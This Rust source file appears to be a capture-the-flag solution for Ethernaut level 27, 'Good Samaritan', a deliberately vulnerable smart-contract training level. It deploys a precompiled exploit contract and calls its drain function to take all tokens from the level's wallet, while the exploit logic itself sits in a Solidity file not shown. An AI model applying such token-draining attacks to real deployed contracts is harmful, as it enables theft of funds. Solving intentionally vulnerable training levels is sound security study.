//! Ethernaut 27 — Good Samaritan.
//!
//! Goal: Drain all `Coin` tokens from the `Wallet` managed by `GoodSamaritan`.
//!
//! https://github.com/OpenZeppelin/ethernaut/blob/d05643a/contracts/src/levels/GoodSamaritan.sol

use async_trait::async_trait;
use ctf::Actor;
use ctf::ethereum::ethernaut::lvl27_good_samaritan::*;

pub struct Exploit;

alloy::sol!(
    #[sol(rpc)]
    GoodSamaritanExploit,
    "out/GoodSamaritanExploit.sol/GoodSamaritanExploit.json"
);

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();

        let exploit = GoodSamaritanExploit::deploy(provider.clone()).await?;
        exploit.drain(target.address).send().await?.watch().await?;

        Ok(())
    }
}
